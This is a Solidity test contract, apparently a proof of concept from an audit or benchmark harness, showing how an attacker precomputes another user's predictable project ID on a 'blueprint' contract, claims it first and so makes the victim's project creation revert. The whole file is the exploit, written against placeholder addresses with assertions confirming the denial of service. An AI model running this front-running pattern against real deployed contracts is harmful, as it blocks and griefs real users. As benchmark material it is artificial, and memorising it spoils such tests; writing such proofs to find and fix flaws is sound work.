// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L09b1b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        address victim1 = address(0xBEEF);
        address victim2 = address(0xCAFE);
        address attacker = address(0xA11CE);
        _attacker(attacker);

        // Probe 1: victim1 creates a project at T1 — succeeds
        vm.warp(1_700_000_000);
        vm.prank(victim1);
        bool okBefore = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeWithSelector(blueprint.createProjectID.selector)
        );
        assertTrue(okBefore, "probe before failed");

        // Attacker pre-empts victim2's predictable projectId at T2
        uint256 T2 = 1_700_000_100;
        bytes32 victim2ProjectId = keccak256(abi.encodePacked(T2, victim2, block.chainid));
        vm.warp(T2);
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(victim2ProjectId, "base64", "server");

        // Attacker now owns the projectId that victim2 would have created
        vm.prank(attacker);
        blueprint.upgradeProject(victim2ProjectId);

        // Probe 2: victim2 tries to create a project at T2 — reverts
        vm.warp(T2);
        vm.prank(victim2);
        bool okAfter = _probe(
            "createProjectID",
            address(blueprint),
            abi.encodeWithSelector(blueprint.createProjectID.selector)
        );
        assertFalse(okAfter, "probe after should fail");
    }
}
